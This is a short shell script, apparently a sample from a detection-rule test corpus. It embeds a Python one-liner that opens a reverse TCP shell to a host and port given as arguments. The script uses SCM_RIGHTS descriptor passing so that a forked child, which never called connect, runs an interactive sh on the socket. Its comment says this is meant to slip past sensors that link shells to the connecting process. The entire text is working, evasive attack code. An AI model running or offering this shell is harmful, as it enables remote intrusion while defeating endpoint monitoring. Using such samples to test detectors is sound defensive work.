#!/bin/sh
# @file python-scm-rights.sh
# @brief One process connects and hands the connection to another over a local socket; the one that receives it, which never connected to anything, starts sh on it.
# @author Santiago Caicedo
#
# source: descriptor passing with SCM_RIGHTS, a way around sensors that tie a shell to the process that called connect
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import os,socket,subprocess,sys
left,right=socket.socketpair()
if os.fork()==0:
    left.close()
    _,fds,_,_=socket.recv_fds(right,16,1)
    subprocess.call(["sh","-i"],stdin=fds[0],stdout=fds[0],stderr=fds[0])
    os._exit(0)
right.close()
s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])))
socket.send_fds(left,[b"x"],[s.fileno()])
s.close()
os.wait()' "$1" "$2"
